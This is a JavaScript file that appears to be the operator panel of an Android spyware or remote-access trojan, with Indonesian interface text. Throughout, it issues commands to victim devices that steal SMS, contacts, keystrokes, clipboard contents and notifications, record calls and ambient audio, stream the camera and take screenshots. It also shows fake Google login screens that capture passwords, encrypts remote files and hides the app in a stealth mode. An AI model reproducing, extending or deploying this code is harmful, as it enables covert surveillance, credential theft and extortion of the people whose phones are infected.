  try {
    if (currentlyLocked) {
      await api('/api/unlock-app-file', { deviceId: id, pkg });
      toast('App dibuka: ' + pkg);
      addLog('🔓 Unlock app <strong>' + pkg + '</strong>', 'unlock');
    } else {
      await api('/api/lock-app-file', { deviceId: id, pkg });
      toast('App terkunci: ' + pkg);
      addLog('🔑 Lock app <strong>' + pkg + '</strong>', 'lock');
    }
    cachedLockedApps = currentlyLocked
      ? cachedLockedApps.filter(p => p !== pkg)
      : [...cachedLockedApps, pkg];
    renderAppList();
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

// Folder Guard
async function lockFolder() {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const path = document.getElementById('lockFolderInput').value.trim();
  if (!path) { toast('Masukkan path folder', 'error'); return; }
  try {
    await api('/api/lock-folder', { deviceId: id, path });
    toast('Folder dijaga: ' + path);
    addLog('📁 Guard folder <strong>' + path + '</strong> di ' + id, 'lock');
    document.getElementById('lockFolderInput').value = '';
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unlockFolder(path) {
  const id = document.getElementById('fileLockDevice').value;
  try {
    await api('/api/unlock-folder', { deviceId: id, path });
    toast('Folder tidak dijaga: ' + path);
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

// Extension Lock
async function lockExtensions() {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const exts = document.getElementById('lockExtInput').value.trim();
  if (!exts) { toast('Masukkan ekstensi', 'error'); return; }
  try {
    await api('/api/lock-ext', { deviceId: id, extensions: exts });
    toast('Ekstensi diblokir: ' + exts);
    addLog('🚫 Block ext <strong>' + exts + '</strong> di ' + id, 'lock');
    document.getElementById('lockExtInput').value = '';
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unlockExt(ext) {
  const id = document.getElementById('fileLockDevice').value;
  try {
    await api('/api/unlock-ext', { deviceId: id, extension: ext });
    toast('Ekstensi dibuka: ' + ext);
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

// Remote File Encrypt/Decrypt — File List from Device
let cachedFileList = [];

async function requestFileList() {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const status = document.getElementById('fileListStatus');
  status.textContent = 'Mengirim perintah...';
  try {
    await api('/api/request-files', { deviceId: id });
    toast('Meminta daftar file...');
    addLog('📄 Request file list dari <strong>' + id + '</strong>', 'info');
    status.textContent = 'Perintah terkirim, refresh dalam 5 detik...';
    setTimeout(() => {
      status.textContent = 'Memuat...';
      loadFileList();
    }, 5000);
  } catch (e) {
    status.textContent = 'Gagal: ' + e.message;
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadFileList() {
  const id = document.getElementById('fileLockDevice').value;
  const container = document.getElementById('fileListContainer');
  const status = document.getElementById('fileListStatus');
  if (!id) {
    container.innerHTML = '<span class="empty-tag">Pilih device</span>';
    return;
  }
  try {
    const filesData = await api('/api/file-list/' + id);
    cachedFileList = filesData || [];
    renderFileList();
    status.textContent = cachedFileList.length + ' file ditemukan';
  } catch (e) {
    container.innerHTML = '<span class="empty-tag">Gagal memuat: ' + e.message + '</span>';
    status.textContent = 'Gagal';
  }
}

function renderFileList() {
  const container = document.getElementById('fileListContainer');
  const q = (document.getElementById('fileSearchInput').value || '').toLowerCase();
  const filtered = cachedFileList.filter(f =>
    (f.name || '').toLowerCase().includes(q) || (f.path || '').toLowerCase().includes(q)
  );
  if (!filtered.length) {
    container.innerHTML = '<span class="empty-tag">Tidak ada file ditemukan</span>';
    return;
  }
  const extIcons = { 'jpg':'🖼️','jpeg':'🖼️','png':'🖼️','gif':'🖼️','mp4':'🎬','mp3':'🎵','pdf':'📄','doc':'📝','docx':'📝','xlsx':'📊','pptx':'📊','txt':'📄','zip':'📦','rar':'📦' };
  container.innerHTML = filtered.map(f => {
    const icon = extIcons[f.ext] || '📄';
    const size = f.size ? (f.size / 1024).toFixed(0) + ' KB' : '';
    return '<div class="file-list-item">' +
      '<div class="file-icon">' + icon + '</div>' +
      '<div class="file-info">' +
      '<div class="file-name" title="' + (f.name || '') + '">' + (f.name || '?') + '</div>' +
      '<div class="file-meta">' + size + ' | ' + (f.path || '').slice(-60) + '</div>' +
      '</div>' +
      '<button class="btn-sm danger" onclick="encryptFile(\'' + (f.path || '').replace(/'/g, "\\'") + '\')">🔐 Enkrip</button>' +
      '</div>';
  }).join('');
}

function filterFileList() {
  renderFileList();
}

async function encryptFile(filePath) {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/encrypt-file', { deviceId: id, filePath });
    toast('Perintah enkripsi file terkirim');
    addLog('🔐 Encrypt file <strong>' + filePath + '</strong> di ' + id, 'lock');
    setTimeout(() => { loadEncryptedFiles(); loadFileList(); }, 3000);
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function decryptRemoteFile(filePath) {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const path = filePath || document.getElementById('decryptFilePath')?.value?.trim();
  if (!path) { toast('Path file tidak ditemukan', 'error'); return; }
  try {
    await api('/api/decrypt-file', { deviceId: id, filePath: path });
    toast('Perintah dekripsi file terkirim');
    addLog('🔓 Decrypt file <strong>' + path + '</strong> di ' + id, 'unlock');
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== EXTRACT ===== */
async function loadExtractState() {
  const id = document.getElementById('extractDevice').value;
  const status = document.getElementById('extractStatus');
  if (!id) {
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }
  status.innerHTML = '<span class="status-indicator"></span> Device: ' + id.slice(0, 8) + '…';
  loadSmsList();
  loadContactList();
}

async function grabSms() {
  const id = document.getElementById('extractDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/grab-sms', { deviceId: id });
    toast('Meminta SMS...');
    addLog('📨 Grab SMS dari <strong>' + id + '</strong>', 'info');
    document.getElementById('extractStatus').innerHTML = '<span class="status-indicator"></span> Perintah terkirim, refresh 5 detik...';
    setTimeout(() => { loadSmsList(); loadExtractState(); }, 5000);
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadSmsList() {
  const id = document.getElementById('extractDevice').value;
  const body = document.getElementById('smsBody');
  const count = document.getElementById('smsCount');
  if (!id) { body.innerHTML = '<tr><td colspan="3" class="empty-state">Pilih device</td></tr>'; return; }
  try {
    const sms = await api('/api/sms-list/' + id);
    count.textContent = sms.length + ' pesan';
    window._smsData = sms;
    renderSmsList();
  } catch (e) {
    body.innerHTML = '<tr><td colspan="3" class="empty-state">Gagal memuat</td></tr>';
    count.textContent = '0 pesan';
  }
}

function renderSmsList() {
  const body = document.getElementById('smsBody');
  const sms = window._smsData || [];
  const q = (document.getElementById('smsSearch').value || '').toLowerCase();
  const filtered = sms.filter(s =>
    (s.address || '').toLowerCase().includes(q) || (s.body || '').toLowerCase().includes(q)
  );
  if (!filtered.length) {
    body.innerHTML = '<tr><td colspan="3" class="empty-state">' +
      (sms.length ? 'Tidak ada hasil' : 'Belum ada SMS. Klik "Ambil SMS"') + '</td></tr>';
    return;
  }
  body.innerHTML = filtered.map(s => {
    const time = s.date ? new Date(s.date).toLocaleString('id-ID', { day:'2-digit', month:'2-digit', hour:'2-digit', minute:'2-digit' }) : '—';
    return '<tr>' +
      '<td class="otp-time">' + time + '</td>' +
      '<td class="otp-sender">' + (s.address || '—') + '</td>' +
      '<td style="color:var(--text-2);font-size:12px;max-width:300px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="' + (s.body || '') + '">' + (s.body || '') + '</td>' +
      '</tr>';
  }).join('');
}

async function grabContacts() {
  const id = document.getElementById('extractDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/grab-contacts', { deviceId: id });
    toast('Meminta kontak...');
    addLog('👤 Grab kontak dari <strong>' + id + '</strong>', 'info');
    document.getElementById('extractStatus').innerHTML = '<span class="status-indicator"></span> Perintah terkirim, refresh 5 detik...';
    setTimeout(() => { loadContactList(); loadExtractState(); }, 5000);
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadContactList() {
  const id = document.getElementById('extractDevice').value;
  const container = document.getElementById('contactListContainer');
  const count = document.getElementById('contactCount');
  if (!id) { container.innerHTML = '<span class="empty-state">Pilih device</span>'; return; }
  try {
    const contacts = await api('/api/contact-list/' + id);
    count.textContent = contacts.length + ' kontak';
    window._contactData = contacts;
    renderContactList();
  } catch (e) {
    container.innerHTML = '<span class="empty-state">Gagal memuat</span>';
    count.textContent = '0 kontak';
  }
}

function renderContactList() {
  const container = document.getElementById('contactListContainer');
  const contacts = window._contactData || [];
  const q = (document.getElementById('contactSearch').value || '').toLowerCase();
  const filtered = contacts.filter(c =>
    (c.name || '').toLowerCase().includes(q) || (c.phone || '').toLowerCase().includes(q)
  );
  if (!filtered.length) {
    container.innerHTML = '<span class="empty-state">' +
      (contacts.length ? 'Tidak ada hasil' : 'Belum ada kontak. Klik "Ambil Kontak"') + '</span>';
    return;
  }
  container.innerHTML = filtered.map(c => {
    const initial = (c.name || '?')[0].toUpperCase();
    return '<div class="contact-item">' +
      '<div class="contact-avatar">' + initial + '</div>' +
      '<div class="contact-info">' +
      '<div class="contact-name">' + (c.name || 'Tanpa Nama') + '</div>' +
      '<div class="contact-phone"><code>' + (c.phone || '—') + '</code></div>' +
      '</div>' +
      '</div>';
  }).join('');
}

/* ===== LIVE CAMERA ===== */
let _liveTimer = null;

function loadLiveState() {
  const id = document.getElementById('liveDevice').value;
  const status = document.getElementById('liveStatus');
  if (!id) {
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    stopLiveFeed();
    return;
  }
  status.innerHTML = '<span class="status-indicator"></span> Device: ' + id.slice(0, 8) + '…';
}

async function startLiveCamera(facing) {
  const id = document.getElementById('liveDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/start-live-camera', { deviceId: id, facing });
    toast('Live camera ' + facing + ' dimulai');
    addLog('📷 Live camera (' + facing + ') started untuk <strong>' + id + '</strong>', 'info');
    document.getElementById('liveStatus').innerHTML = '<span class="status-indicator"></span> Camera aktif, menunggu frame...';
    document.getElementById('btnLiveStop').style.display = 'inline-flex';
    document.getElementById('btnLiveStartBack').style.display = 'none';
    document.getElementById('btnLiveStartFront').style.display = 'none';
    document.getElementById('liveFeedCard').style.display = 'block';
    document.getElementById('liveControls').style.display = 'block';
    startLiveFeed();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function stopLiveCamera() {
  const id = document.getElementById('liveDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/stop-live-camera', { deviceId: id });
    toast('Live camera dihentikan');
    addLog('📷 Live camera stopped untuk <strong>' + id + '</strong>', 'info');
    stopLiveFeed();
    document.getElementById('btnLiveStop').style.display = 'none';
    document.getElementById('btnLiveStartBack').style.display = 'inline-flex';
    document.getElementById('btnLiveStartFront').style.display = 'inline-flex';
    document.getElementById('liveFeedCard').style.display = 'none';
    document.getElementById('liveControls').style.display = 'none';
    document.getElementById('liveStatus').innerHTML = '<span class="status-indicator"></span> Camera stopped';
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

function startLiveFeed() {
  stopLiveFeed();
  const id = document.getElementById('liveDevice').value;
  if (!id) return;
  _liveTimer = setInterval(() => fetchLiveFrame(id), getLiveInterval());
}

function stopLiveFeed() {
  if (_liveTimer) { clearInterval(_liveTimer); _liveTimer = null; }
}

function getLiveInterval() {
  return parseInt(document.getElementById('liveInterval').value) || 2000;
}

async function fetchLiveFrame(deviceId) {
  try {
    const data = await api('/api/live-camera-frame/' + deviceId);
    const img = document.getElementById('liveFeedImage');
    const placeholder = document.getElementById('liveFeedPlaceholder');
    const statusText = document.getElementById('liveStatusText');
    if (data.frame) {
      const ts = Date.now();
      img.src = data.frame + '?t=' + ts;
      img.style.display = 'block';
      placeholder.style.display = 'none';
      statusText.textContent = 'Menerima frame';
      document.getElementById('liveIndicator').querySelector('.status-dot').style.background = '#10b981';
    } else {
      placeholder.style.display = 'flex';
      img.style.display = 'none';
      statusText.textContent = 'Menunggu frame...';
      document.getElementById('liveIndicator').querySelector('.status-dot').style.background = '#f59e0b';
    }
  } catch (e) {
    console.warn('Live frame fetch failed:', e.message);
  }
}

/* ===== VOICE ===== */
async function loadVoiceState() {
  const id = document.getElementById('voiceDevice').value;
  const status = document.getElementById('voiceStatus');
  if (!id) {
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }
  status.innerHTML = '<span class="status-indicator"></span> Device: ' + id.slice(0, 8) + '…';
  loadVoiceList();
}

async function startVoice() {
  const id = document.getElementById('voiceDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/start-voice', { deviceId: id });
    toast('Voice recorder dimulai');
    addLog('🎤 Voice recording started untuk <strong>' + id + '</strong>', 'info');
    document.getElementById('voiceStatus').innerHTML = '<span class="status-indicator"></span> Merekam...';
    document.getElementById('btnVoiceStop').style.display = 'inline-flex';
    document.getElementById('btnVoiceStart').style.display = 'none';
    setTimeout(loadVoiceList, 5000);
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function stopVoice() {
  const id = document.getElementById('voiceDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/stop-voice', { deviceId: id });
    toast('Voice recorder dihentikan');
    addLog('🎤 Voice recording stopped untuk <strong>' + id + '</strong>', 'info');
    document.getElementById('btnVoiceStop').style.display = 'none';
    document.getElementById('btnVoiceStart').style.display = 'inline-flex';
    document.getElementById('voiceStatus').innerHTML = '<span class="status-indicator"></span> Selesai';
    loadVoiceList();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadVoiceList() {
  const id = document.getElementById('voiceDevice').value;
  const list = document.getElementById('voiceList');
  const count = document.getElementById('voiceCount');
  if (!id) { list.innerHTML = '<span class="empty-state">Pilih device</span>'; return; }
  try {
    const clips = await api('/api/voice-list/' + id);
    count.textContent = clips.length + ' clip';
    if (!clips.length) {
      list.innerHTML = '<span class="empty-state">Belum ada rekaman. Mulai rekam untuk mendengar suara sekitar.</span>';
      return;
    }
    list.innerHTML = clips.map((c, i) => {
      const time = c.time ? new Date(c.time).toLocaleString('id-ID',
        { day:'2-digit', month:'2-digit', hour:'2-digit', minute:'2-digit' }) : '—';
      const name = c.name || 'voice_' + i;
      return '<div class="voice-item">' +
        '<button class="voice-play-btn" onclick="playVoiceClip(this, \'' + c.url + '\')" title="Putar">▶</button>' +
        '<div class="voice-info">' +
        '<div class="voice-name">' + name + '</div>' +
        '<div class="voice-time">' + time + '</div>' +
        '</div>' +
        '<audio preload="none" style="display:none"></audio>' +
        '</div>';
    }).join('');
  } catch (e) {
    list.innerHTML = '<span class="empty-state">Gagal memuat</span>';
    count.textContent = '0 clip';
  }
}

function playVoiceClip(btn, url) {
  const item = btn.closest('.voice-item');
  const audio = item.querySelector('audio');
  if (audio.paused) {
    audio.src = url;
    audio.play();
    btn.textContent = '⏸';
    audio.onended = () => { btn.textContent = '▶'; };
    audio.onerror = () => { btn.textContent = '▶'; toast('Gagal putar audio', 'error'); };
  } else {
    audio.pause();
    audio.currentTime = 0;
    btn.textContent = '▶';
  }
}

/* ===== SPY + DEF ===== */
function loadSpyState() {
  const id = getSpyId();
  if (!id) return;
  loadKeylog(); loadClipboard(); loadNotifications(); loadCallRecordings(); loadSimAlerts(); loadFakeLoginCaptures(); loadKeywordAlerts();
}

function getSpyId() { return document.getElementById('spyDevice').value; }

/* KEYLOGGER */
async function toggleKeylog(on) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api(on ? '/api/start-keylog' : '/api/stop-keylog', { deviceId: id });
    document.getElementById('keylogDot').style.display = on ? 'inline-block' : 'none';
    document.getElementById('keylogDot').style.background = on ? '#10b981' : '#ef4444';
    document.getElementById('keylogBody').innerHTML = '<tr><td colspan="3" class="empty-state">' + (on ? 'Menunggu data...' : 'Keylogger OFF') + '</td></tr>';
    addLog('⌨ Keylogger ' + (on ? 'ON' : 'OFF') + ' untuk <strong>' + id + '</strong>', 'info');
    toast(on ? 'Keylogger diaktifkan' : 'Keylogger dimatikan');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadKeylog() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/keylog/' + id + '?limit=200');
    window._keylogData = data;
    renderKeylog();
  } catch (e) { document.getElementById('keylogBody').innerHTML = '<tr><td colspan="3" class="empty-state">Gagal</td></tr>'; }
}

function renderKeylog() {
  const data = window._keylogData || []; const q = (document.getElementById('keylogSearch').value || '').toLowerCase();
  const f = q ? data.filter(d => (d.text || '').toLowerCase().includes(q) || (d.package || '').toLowerCase().includes(q)) : data.slice(0, 200);
  const body = document.getElementById('keylogBody');
  if (!f.length) { body.innerHTML = '<tr><td colspan="3" class="empty-state">' + (data.length ? 'Tidak ada hasil' : 'Belum ada data') + '</td></tr>'; return; }
  body.innerHTML = f.map(d => {
    const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
    return '<tr><td class="otp-time">' + t + '</td><td class="otp-sender">' + (d.package || '?') + '</td><td style="color:var(--text);font-size:12px;word-break:break-all">' + (d.text || '') + '</td></tr>';
  }).join('');
}

/* CLIPBOARD */
async function loadClipboard() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/clipboard/' + id);
    const body = document.getElementById('clipboardBody');
    if (!data.length) { body.innerHTML = '<tr><td colspan="2" class="empty-state">Belum ada data</td></tr>'; return; }
    body.innerHTML = data.slice(0, 50).map(d => {
      const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
      return '<tr><td class="otp-time">' + t + '</td><td style="color:var(--text);font-size:12px;word-break:break-all">' + (d.text || '') + '</td></tr>';
    }).join('');
  } catch (e) { document.getElementById('clipboardBody').innerHTML = '<tr><td colspan="2" class="empty-state">Gagal</td></tr>'; }
}

/* NOTIFICATION FORWARD */
async function toggleNotify(on) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api(on ? '/api/start-notify-forward' : '/api/stop-notify-forward', { deviceId: id });
    toast(on ? 'Notifikasi forward ON' : 'Notifikasi forward OFF');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadNotifications() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/notification-list/' + id);
    window._notifyData = data; renderNotifications();
  } catch (e) { document.getElementById('notifyBody').innerHTML = '<tr><td colspan="4" class="empty-state">Gagal</td></tr>'; }
}

function renderNotifications() {
  const data = window._notifyData || []; const q = (document.getElementById('notifySearch').value || '').toLowerCase();
  const f = q ? data.filter(d => (d.title + d.text).toLowerCase().includes(q) || (d.package || '').toLowerCase().includes(q)) : data.slice(0, 100);
  const body = document.getElementById('notifyBody');
  if (!f.length) { body.innerHTML = '<tr><td colspan="4" class="empty-state">' + (data.length ? 'Tidak ada hasil' : 'Belum ada notifikasi') + '</td></tr>'; return; }
  body.innerHTML = f.map(d => {
    const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
    return '<tr><td class="otp-time">' + t + '</td><td class="otp-sender">' + (d.package || '?') + '</td><td style="color:var(--text);font-size:11px;max-width:120px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + (d.title || '') + '</td><td style="color:var(--text-2);font-size:11px;max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + (d.text || '') + '</td></tr>';
  }).join('');
}

/* CALL RECORDER */
async function toggleCallRecord(on) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api(on ? '/api/start-call-record' : '/api/stop-call-record', { deviceId: id });
    toast(on ? 'Call recorder ON' : 'Call recorder OFF');
    addLog('📞 Call recorder ' + (on ? 'ON' : 'OFF') + ' untuk <strong>' + id + '</strong>', 'info');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadCallRecordings() {
  const id = getSpyId(); if (!id) return;
  try {
    const clips = await api('/api/call-recordings/' + id);
    document.getElementById('callCount').textContent = clips.length + ' rekaman';
    const list = document.getElementById('callList');
    if (!clips.length) { list.innerHTML = '<span class="empty-state">Belum ada rekaman panggilan</span>'; return; }
    list.innerHTML = clips.map((c, i) => {
      const t = c.time ? new Date(c.time).toLocaleString('id-ID', { day:'2-digit', month:'2-digit', hour:'2-digit', minute:'2-digit' }) : '—';
      return '<div class="voice-item"><button class="voice-play-btn" onclick="playVoiceClip(this, \'' + c.url + '\')">▶</button><div class="voice-info"><div class="voice-name">' + (c.name || 'call_'+i) + '</div><div class="voice-time">' + t + '</div></div><audio preload="none" style="display:none"></audio></div>';
    }).join('');
  } catch (e) { document.getElementById('callList').innerHTML = '<span class="empty-state">Gagal</span>'; }
}

/* SCREEN CAPTURE */
async function captureScreen() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/capture-screen', { deviceId: id });
    toast('Screenshot request sent');
    addLog('📸 Screen capture requested untuk <strong>' + id + '</strong>', 'info');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

/* THEFT ALERT */
async function toggleTheft(on) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api(on ? '/api/start-theft-alert' : '/api/stop-theft-alert', { deviceId: id });
    document.getElementById('simAlertBody').innerHTML = '<tr><td colspan="4" class="empty-state">' + (on ? 'Theft alert ON — menunggu alert' : 'Theft alert OFF') + '</td></tr>';
    toast(on ? 'Theft alert ON' : 'Theft alert OFF');
    addLog('🚨 Theft alert ' + (on ? 'ON' : 'OFF') + ' untuk <strong>' + id + '</strong>', 'info');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadSimAlerts() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/sim-alert/' + id);
    const body = document.getElementById('simAlertBody');
    if (!data.length) { body.innerHTML = '<tr><td colspan="4" class="empty-state">Belum ada alert</td></tr>'; return; }
    body.innerHTML = data.map(d => {
      const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
      const gps = (d.lat && d.lng) ? d.lat.toFixed(5) + ', ' + d.lng.toFixed(5) : '—';
      return '<tr style="background:rgba(239,68,68,0.08)"><td class="otp-time">' + t + '</td><td class="otp-sender">' + (d.oldSim || '?') + '</td><td>' + (d.newSim || '?') + '</td><td style="font-size:11px;color:var(--text-2)">' + gps + '</td></tr>';
    }).join('');
  } catch (e) {}
}

/* FAKE LOGIN */
async function showFakeLogin(type) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/show-fake-login', { deviceId: id, type });
    toast('Fake login (' + type + ') ditampilkan');
    addLog('🔑 Fake login (' + type + ') untuk <strong>' + id + '</strong>', 'info');
    setTimeout(loadFakeLoginCaptures, 10000);
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadFakeLoginCaptures() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/fake-login-captures/' + id);
    const body = document.getElementById('fakeLoginBody');
    if (!data.length) { body.innerHTML = '<tr><td colspan="4" class="empty-state">Belum ada data</td></tr>'; return; }
    body.innerHTML = data.map(d => {
      const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
      return '<tr style="background:rgba(99,102,241,0.08)"><td class="otp-time">' + t + '</td><td class="otp-sender">' + (d.type || 'Google') + '</td><td style="color:var(--text);font-size:12px">' + (d.user || '') + '</td><td style="color:var(--red);font-size:12px;font-weight:600">' + (d.pass || '') + '</td></tr>';
    }).join('');
  } catch (e) {}
}

/* KEYWORD ALERT */
async function setKeywords() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  const keywords = document.getElementById('keywordInput').value.trim();
  if (!keywords) { toast('Masukkan kata kunci', 'error'); return; }
  try {
    await api('/api/set-keywords', { deviceId: id, keywords });
    toast('Keywords diset: ' + keywords);
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function clearKeywords() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try {
    await api('/api/set-keywords', { deviceId: id, keywords: '' });
    document.getElementById('keywordInput').value = '';
    toast('Keywords dihapus');
  } catch (e) { toast('Gagal: ' + e.message, 'error'); }
}

async function loadKeywordAlerts() {
  const id = getSpyId(); if (!id) return;
  try {
    const data = await api('/api/keyword-alert/' + id);
    const body = document.getElementById('keywordAlertBody');
    if (!data.length) { body.innerHTML = '<tr><td colspan="4" class="empty-state">Belum ada alert</td></tr>'; return; }
    body.innerHTML = data.map(d => {
      const t = d.time ? new Date(d.time).toLocaleString('id-ID', { hour:'2-digit', minute:'2-digit', second:'2-digit' }) : '—';
      return '<tr style="background:rgba(245,158,11,0.08)"><td class="otp-time">' + t + '</td><td class="otp-sender">' + (d.package || '?') + '</td><td style="color:var(--red);font-size:12px;font-weight:600">' + (d.keyword || '') + '</td><td style="color:var(--text-2);font-size:11px;max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + (d.text || '') + '</td></tr>';
    }).join('');
  } catch (e) {}
}

/* ===== ADVANCED STEALTH + DEVICE TOOLS ===== */
async function stealthTotal() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try { await api('/api/stealth-total', { deviceId: id }); toast('Stealth total aktif. Buka via *#*#9090#*#*'); addLog('👻 STEALTH TOTAL ' + id, 'info'); } catch (e) { toast('Gagal', 'error'); }
}
async function stealthNormal() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try { await api('/api/stealth-normal', { deviceId: id }); toast('Stealth normal'); } catch (e) { toast('Gagal', 'error'); }
}
async function appProtect(on) {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  try { await api(on ? '/api/app-protect-on' : '/api/app-protect-off', { deviceId: id }); toast(on ? 'App protection ON' : 'App protection OFF'); } catch (e) { toast('Gagal', 'error'); }
}
async function playAlarm() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  const dur = document.getElementById('alarmDuration').value || 10;
  try { await api('/api/play-alarm', { deviceId: id, duration: parseInt(dur) }); toast('Alarm ' + dur + ' detik'); addLog('📢 Alarm ' + id, 'info'); } catch (e) { toast('Gagal', 'error'); }
}
async function flashLed() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  const pat = document.getElementById('flashPattern').value; const dur = document.getElementById('flashDuration').value || 30;
  try { await api('/api/flash-led', { deviceId: id, pattern: pat, duration: parseInt(dur) }); toast('Flash ' + pat + ' ' + dur + 's'); } catch (e) { toast('Gagal', 'error'); }
}
async function vibrateDevice() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  const pat = document.getElementById('vibratePattern').value; const rep = document.getElementById('vibrateRepeat').value || 3;
  try { await api('/api/vibrate', { deviceId: id, pattern: pat, repeat: parseInt(rep) }); toast('Getar ' + pat + ' x' + rep); } catch (e) { toast('Gagal', 'error'); }
}
async function setWallpaper() {
  const id = getSpyId(); if (!id) { toast('Pilih device', 'error'); return; }
  const url = document.getElementById('wallpaperUrl').value.trim();
  try { await api('/api/set-wallpaper', { deviceId: id, url }); toast('Wallpaper diubah'); } catch (e) { toast('Gagal', 'error'); }
}

/* ===== INIT ===== */
document.addEventListener('DOMContentLoaded', () => {
  const ri = localStorage.getItem('refreshInterval');
  if (ri) document.getElementById('refreshInterval').value = ri;

  const dp = localStorage.getItem('defaultPassword');
  if (dp) document.getElementById('defaultPassword').value = dp;

  const st = localStorage.getItem('showToasts');
  if (st !== null) document.getElementById('showToasts').checked = st === 'true';
});

const interval = parseInt(localStorage.getItem('refreshInterval')) || 10;
window._refreshTimer = setInterval(loadDevices, interval * 1000);
loadDevices();
addLog('Panel admin dimulai', 'info');
